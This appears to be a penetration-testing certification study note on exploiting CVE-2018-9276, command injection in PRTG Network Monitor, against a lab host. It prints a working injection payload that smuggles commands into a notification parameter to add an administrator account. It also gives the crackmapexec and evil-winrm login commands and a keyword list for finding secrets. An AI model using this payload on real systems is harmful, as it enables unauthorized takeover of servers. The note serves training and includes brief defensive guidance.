```markdown
---
tags:
  - cpts
  - penetration-testing
  - prtg-network-monitor-attacks
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# ⚔️ PRTG Network Monitor Attacks

> **🎯 Objective:** Exploit PRTG Network Monitor's command injection vulnerability (CVE-2018-9276) for authenticated remote code execution through notification system abuse.

## Overview

PRTG Network Monitor is an agentless network monitoring software running on Windows. Common ports: **80, 443, 8080**. Vulnerable versions **< 18.2.39** suffer from authenticated command injection in notification parameters.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -A -Pn STMIP
```

### Service-Specific Enumeration
N/A

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| CVE-2018-9276 - Authenticated Command Injection | Full system compromise with administrative privileges | Critical |

### Misconfiguration Checklist
- [ ] Notification parameters are not sanitized before execution.
- [ ] Default credentials are in use.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Notification Parameter Injection
```bash
# Navigate to: https://STMIP:8080
# Login: prtgadmin:Password123

# Create Malicious Notification:
- Setup → Account Settings → Notifications
- Add new notification (name: any)
- Enable "Execute Program"
- Program File: Demo exe notification - outfile.ps1
- Parameter: 
```powershell
test.txt;net user prtgadm1 Pwn3d_by_PRTG! /add;net localgroup administrators prtgadm1 /add
```
- Save notification

# Execute Command Injection:
- Click Test button to trigger notification
- Command executes: creates user + adds to administrators

# Verify Access:
sudo crackmapexec smb STMIP -u prtgadm1 -p 'Pwn3d_by_PRTG!'
# Expected: (Pwn3d!) - confirms admin access

# Connect via Evil-WinRM
evil-winrm -i STMIP -u prtgadm1 -p 'Pwn3d_by_PRTG!'

# Read flag
type C:\Users\Administrator\Desktop\flag.txt
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo crackmapexec smb STMIP -u prtgadm1 -p 'Pwn3d_by_PRTG!'
evil-winrm -i STMIP -u prtgadm1 -p 'Pwn3d_by_PRTG!'
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
PRTG Network Monitor Attacks
  ├── Discovery & Enumeration
  │   └── Initial Reconnaissance (nmap)
  ├── Vulnerability Identification
  │   └── CVE-2018-9276 - Authenticated Command Injection
  ├── Exploitation
  │   └── Notification Parameter Injection
  └── Post-Exploitation
      ├── Privilege Escalation (crackmapexec, evil-winrm)
```

> [!SUCCESS] PRTG Rule of Thumb
> Always check for command injection vulnerabilities in notification systems.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Notification Parameter Injection | Monitor logs for unauthorized commands executed via notifications. | Sanitize and validate all input parameters before execution. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. PRTG Network Monitor versions < 18.2.39 are vulnerable to authenticated command injection.
> 2. Exploit notification system abuse for remote code execution.
> 3. Verify administrative access after exploitation.

---

## 🔗 Related Topics

- [[Patching Vulnerabilities]]
- [[Windows Privilege Escalation]]
- [[Command Injection]]

---

## 🧪 Practice

- [ ] HTB Room: PRTG Network Monitor
- [ ] CTF Challenge: Notification System Abuse
- [ ] Reproduce exploit manually without tools
```